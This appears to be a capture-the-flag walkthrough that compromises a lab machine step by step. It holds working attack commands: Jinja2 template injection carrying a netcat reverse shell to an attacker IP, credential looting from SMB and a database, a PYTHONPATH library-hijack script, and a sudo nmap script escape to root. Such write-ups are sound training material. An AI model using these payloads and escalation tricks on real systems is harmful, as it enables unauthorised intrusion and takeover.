# Walkthrough for the CTF

Running a nmap Scan: 

```
sudo nmap -sVC -T5 -A 10.10.150.36
```

Shortened Output:

```
Nmap scan report for localhost (10.10.150.36)
Host is up (0.051s latency).
Not shown: 996 closed tcp ports (reset)
PORT     STATE SERVICE     VERSION
22/tcp   open  ssh         OpenSSH 8.2p1 Ubuntu 4ubuntu0.13 (Ubuntu Linux; protocol 2.0)
139/tcp  open  netbios-ssn Samba smbd 4.6.2
445/tcp  open  netbios-ssn Samba smbd 4.6.2
8080/tcp open  http-proxy  Werkzeug/3.0.6 Python/3.8.10
```

Scanning the Webserver on port 8080 via:

gobuster dir -u http://10.10.150.36:8080 -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt

===============================================================
```
Gobuster v3.6
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     http://10.10.150.36:8080
[+] Method:                  GET
[+] Threads:                 10
[+] Wordlist:                /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
[+] Negative Status codes:   404
[+] User Agent:              gobuster/3.6
[+] Timeout:                 10s
===============================================================
Starting gobuster in directory enumeration mode
===============================================================
/admin                (Status: 200) [Size: 1821]
/upload               (Status: 200) [Size: 4531]
/show                 (Status: 200) [Size: 2152]
```

On /show we can search for files, since its a python webserver we can assume its using flask and the Jinja2 Template Engine. Testing it for SSTI via {{ 7 * 7 }}:

```
File: {{7*7}} Exists: False Search result: 49.
``` 
This means its Vulnerable to SSTI

Using the following Jinja2 Reverse Shell Template:

```
{{ namespace.__init__.__globals__.os.popen('rm -f /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 10.14.84.210 8787 >/tmp/f').read() }}
```

Catching the Shell via: 
```
nc -lvnp 8787
```

Stabilizing the Shell:

```
python3 -c 'import pty; pty.spawn("/bin/bash");'
export TERM=xterm
Ctrl+Z
stty raw -echo;fg;
```

Checking our Permissions

```
www-data@research:/opt/ctf/flask_app$ whoami
www-data
```

We are www-data inside the Webserver Directory.

Running 
```
ls -la
``` 
we can see some interesting files.

1) Inside app.py we can see the hardcoded login for the /admin route, it reveals nothing interesting
2) flag.txt is the first flag
3) Inside .notice we can see the credentials for the SMB share we enumerated in the first stage

Connecting to the SMB Share via: 

```
smbclient //10.10.150.36/resources -U researcher_smb
```

Inside the share we have database.db and validator.py:

- Downloading validator.py via the get command, maybe its useful in the future
- Downloading database.db

Exploring the Database via: 

```
sqlitebrowser database.db

```
- Reveals the SSH Login for the user junior

use: 

```
ssh junior@10.10.150.36 to connect 

```
- Inside juniors home directory we get the junior flag

enumerating via:

```
junior@research:~$ sudo -l
Matching Defaults entries for junior on research:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User junior may run the following commands on research:
    (rick) SETENV: NOPASSWD: /usr/bin/python3 /home/rick/validator.py
```
    
It appears as junior is able to run the script validator.py in behalf of rick. Assuming validator.py is the same as in the SMB share
we see that the script imports a module called hasher and we are able to SETENV which results into Library Hijacking.

Creating the malicious hasher.py inside the /tmp directory as junior with the following content: 

```
nano /tmp/hasher.py

```
Its content:

```
import os,pty
def run():
    print("malicious hasher running — spawning shell")
    os.execv("/bin/sh", ["/bin/sh"])
```
    
Making it executable: 

```
chmod +x /tmp/hasher.py

```
Now running the following: 

```
sudo -u rick PYTHONPATH=/tmp /usr/bin/python3 /home/rick/validator.py

```
Results in a shell as rick

Here we can stabilize the shell again as before

Inside ricks home directory we can find flag.txt as well as a congrats.txt

It tells us that rick is now able to run nmap as root, ordered by the blue team

verifying it via:
```

rick@research:~$ sudo -l
Matching Defaults entries for rick on research:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User rick may run the following commands on research:
    (ALL) NOPASSWD: /usr/bin/nmap
```


too bad the blue team doesnt know what a GTFO Binary is.

Using the following commands we can get a shell as root:

```
rick@research:~$ TF=$(mktemp)
rick@research:~$ echo 'os.execute("/bin/sh")' > $TF
rick@research:~$ sudo nmap --script=$TF
```

Note that the shell does not show what you type, blindly type: 

```
cat /root/flag.txt
```




    


